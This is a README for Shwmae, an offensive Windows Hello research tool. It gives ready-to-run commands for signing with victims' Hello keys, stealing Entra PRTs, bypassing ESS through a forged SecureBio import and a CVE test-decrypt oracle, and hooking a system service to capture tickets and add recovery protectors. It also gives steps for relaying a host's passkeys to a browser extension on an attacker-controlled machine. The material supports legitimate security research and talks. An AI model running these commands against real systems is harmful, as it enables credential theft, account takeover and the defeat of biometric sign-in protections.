# Shwmae

Shwmae is a privileged Windows Hello research tool originally released with the DEF CON 32 talk *Abusing Windows Hello Without a Severed Hand*. The tool was updated as part of the Black Hat Europe 2026 talk *Who's fingerprint is it anyway? Three bypasses in Windows Hello ESS*. It supports legacy and Enhanced Sign-In Security (ESS) containers, although some legacy operations remain incomplete.

Run it from an elevated session. Most operations require `SeDebugPrivilege` and `SeImpersonatePrivilege`.

The build copies `ShwmaeHook.dll` beside `Shwmae.exe` in the resolved MSBuild
target directory.

## Commands

```text
enum       Enumerate Windows Hello containers, protectors, keys and credentials
sign       Sign Base64-decoded data with a named Windows Hello key
prt        Obtain an Entra PRT and, when available, a partial TGT
webauthn   Proxy WebAuthn assertion requests from ShwmaeExt
dump       Attempt to export a legacy software-backed private key
recovery   Recovery operations:
             hook     Capture tickets and temporarily exercise protector creation
             add      Add a protector, or exercise one with supplied tickets
             decrypt  Decrypt an Entra recovery key
decrypt    Decrypt a Base64-encoded VTL1 blob
```

`enum` is the default command.

## ESS authentication

ESS operations support these authentication modes:

- `Official` (default): authenticate using `--pin`, a biometric fallback secret, `--recovery-token`, or recovery JSON supplied with `--recovery-blob` or `--recovery-file`.
- `PrintForge`: exploit a foreign-import-vulnerable SecureBio protector store. This requires a SecureBio store version below 2.
- `Exploit`: use the CVE-2025-47969 test-decrypt oracle. This works only when the installed NgcIso build still exposes that oracle.

VBS local keys can only be obtained with a suitable secure-kernel-mode debugger.
Once obtained, they can be supplied with one or more
`--vbs-lk key_id:hex_key` values.

NgcIso RPC operation numbers are loaded from `NgcIsoAbi.json`. An embedded copy is used if the external file is missing. Run `Update-NgcIsoAbi.ps1` on the target host to update it.

When `sign`, `prt`, `webauthn`, or `recovery add` authenticates a PIN protector,
Shwmae temporarily stops the NGC services, starts a private NgcIso instance,
imports the containers, and restores the services on exit. Other protector
types and cached tickets use the existing NgcIso instance. Enumeration never
uses the private-host sequence. Replacing NgcIso for PIN authentication clears
the existing ticket cache; those tickets remain unavailable until the user
authenticates again.

## Examples

### `enum`

Enumerate containers:

```powershell
.\Shwmae.exe
.\Shwmae.exe enum --sid S-1-5-21-... --pin 123456
.\Shwmae.exe enum --fetch-pdb
```

Enumeration prints cached protector tickets held by NgcSvc. Ticket inventory
supports ARM64 and AMD64 and requires a matching NgcSvc cache-table RVA in
`NgcIsoAbi.json`. Use `--fetch-pdb` to download and parse the installed
`ngcsvc.dll` PDB directly instead of using the ABI mapping.

### `recovery`

#### `recovery hook`

Wait for the next successful protector authentication and exercise recovery
protector creation (`--timeout 0` waits until Ctrl+C):

```powershell
.\Shwmae.exe recovery hook --timeout 60
```

Run this x64-only path from an elevated prompt. It resolves the matching
`NgcIsoCtnr.pdb`, temporarily loads `ShwmaeHook.dll` into `NgcCtnrSvc`, and
removes the hooks and unloads the DLL after capturing the authenticated
container ID and reusable cache ticket, and duplicating the transaction ticket.
It then exports and removes the existing in-memory recovery protector, creates
a temporary protector with both tickets, prints its recovery JSON, removes it,
and restores the original protector. The on-disk protector is never changed.

#### `recovery add`

The same recovery transaction can be run manually with previously captured
values:

```powershell
.\Shwmae.exe recovery add --container-id "<container-guid>" `
  --cache-ticket 0x1111111111111111 --ticket 0x0123456789ABCDEF
```

Add a recovery protector and save its authentication material:

```powershell
.\Shwmae.exe recovery add --sid S-1-12-1-... --pin 12345678 --recovery-file recovery.json
.\Shwmae.exe recovery add --sid S-1-12-1-... --auth-mode PrintForge --recovery-file recovery.json
```

The generated JSON contains `recoveryProtector` and `secretStore`. Use it later with any command accepting the common authentication options:

```powershell
.\Shwmae.exe sign --sid S-1-12-1-... --key-name "FIDO_AUTHENTICATOR//..." --data Qmxh --recovery-file recovery.json
```

#### `recovery decrypt`

Decrypt an Entra recovery key with an existing recovery access token:

```powershell
.\Shwmae.exe recovery decrypt --recovery-key "<encrypted-key>" --recovery-token "<token>"
```

### `sign`

Sign data. `--data` is decoded from Base64 and signed using SHA-256; the signature is returned as Base64:

```powershell
.\Shwmae.exe sign --sid S-1-5-21-... --key-name "FIDO_AUTHENTICATOR//..." --data Qmxh --pin 123456
.\Shwmae.exe sign --sid S-1-5-21-... --key-name "FIDO_AUTHENTICATOR//..." --data Qmxh --auth-mode PrintForge
.\Shwmae.exe sign --sid S-1-5-21-... --key-name "FIDO_AUTHENTICATOR//..." --data Qmxh --ticket 0x0123456789ABCDEF
```

The active signing path is intended for modern ESS containers; legacy signing remains incomplete.

### `prt`

Obtain an initial PRT from a modern ESS container:

```powershell
.\Shwmae.exe prt --sid S-1-12-1-... --pin 12345678
.\Shwmae.exe prt --sid S-1-12-1-... --ticket 0x0123456789ABCDEF
```

Renew an existing PRT using the wrapped session-key blob printed by Shwmae:

```powershell
.\Shwmae.exe prt --sid S-1-12-1-... --renew --prt "<refresh-token>" --session-key "<wrapped-session-key>"
```

Renewal uses KDFv2 by default and the device transport key. It does not authenticate
an NGC protector or restart NgcIso. Use `--kdfv1` only for a legacy KDFv1 token.

### `decrypt`

Decrypt a VTL1 blob using supplied VBS local keys or the vulnerable test oracle:

```powershell
.\Shwmae.exe decrypt --vtl1blob "<base64>" --vbs-lk 1:<hex-key>
.\Shwmae.exe decrypt --vtl1blob "<base64>" --auth-mode Exploit
```

### `webauthn`

Start the WebAuthn proxy on its default port, 8000:

```powershell
.\Shwmae.exe webauthn --pin 12345678
.\Shwmae.exe webauthn --auth-mode PrintForge
.\Shwmae.exe webauthn --ticket 0x0123456789ABCDEF
```

The proxy supports legacy and ESS passkeys. The unpacked browser extension is in `ShwmaeExt`.

### `dump`

Export a legacy software-backed key:

```powershell
.\Shwmae.exe dump --key-name "login.windows.net/<tenant>/<user>" --pin 123456
```

TPM-backed and ESS keys cannot be exported.
The legacy software-key export path is also currently incomplete.

## WebAuthn proxy

The `webauthn` command starts an HTTP listener on the Windows host running
Shwmae. It is designed to be paired with the unpacked `ShwmaeExt` browser
extension running on an attacker-controlled machine. The extension connects
back to the Shwmae listener and relays WebAuthn assertion requests from the
attacker's browser to the passkeys available on the Windows host.

The relay provides transparent passkey login to websites. From the website's
perspective, it receives a normal WebAuthn assertion for its relying-party ID
and challenge. The website does not need to be modified or made aware of the
relay. The passkey private key remains on the Windows host, where Shwmae signs
the challenge and returns only the resulting assertion to the extension.

The flow is:

1. Start `Shwmae.exe webauthn` from an elevated session on the Windows host.
   The listener binds to port 8000 by default. Use `--port` to select another
   port.
2. Load the unpacked `ShwmaeExt` directory as a browser extension on the
   attacker-controlled machine.
3. Open the extension and set the listener URL to the reachable Shwmae host,
   for example `http://192.0.2.10:8000`.
4. The extension queries the listener and displays the relying parties for
   which the Windows host has enrolled passkeys.
5. Browse to one of those websites and start its normal passkey sign-in flow.
   The extension intercepts `navigator.credentials.get`, presents the matching
   accounts, and forwards the selected request to Shwmae.
6. Shwmae authenticates the corresponding Windows Hello container, creates the
   assertion, and returns it to the extension. The extension supplies that
   assertion to the website as the result of the original WebAuthn request.

Only WebAuthn authentication requests are relayed. Passkey registration through
`navigator.credentials.create` is not intercepted. The listener exposes the
`/shwmae/keys` and `/shwmae/challenge` endpoints and permits cross-origin
requests. It does not provide its own client authentication or TLS, so expose
it only on a controlled network and restrict access with the host firewall.

## DPAPI keys

To avoid reading the `DPAPI_SYSTEM` LSA secret, provide the 20-byte keys as 40 hexadecimal characters:

```powershell
.\Shwmae.exe --system-dpapi <40-hex-characters> --machine-dpapi <40-hex-characters>
```
